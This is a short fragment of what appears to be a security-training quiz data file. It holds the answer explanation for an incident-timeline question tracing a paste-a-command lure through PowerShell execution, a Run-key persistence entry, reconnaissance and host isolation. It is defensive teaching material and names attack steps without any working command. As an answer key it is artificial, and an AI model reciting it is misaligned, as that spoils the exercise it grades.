        explanation: "08:47 WS-MED-045 meets the lure; 09:12:38 Sanne's Edge loads the page and the script; 09:13:22 the click copies the command; 09:13:41 the paste starts PowerShell and updates RunMRU; 09:13:44 the loader block is compiled; 09:13:47 the Run value is written just before the helper starts; 09:15 systeminfo; 09:31:08 the isolation. The proxy's times are an hour later on its local clock: convert them before you sort.",
        xp: 40,
      },
    ],
  },
];
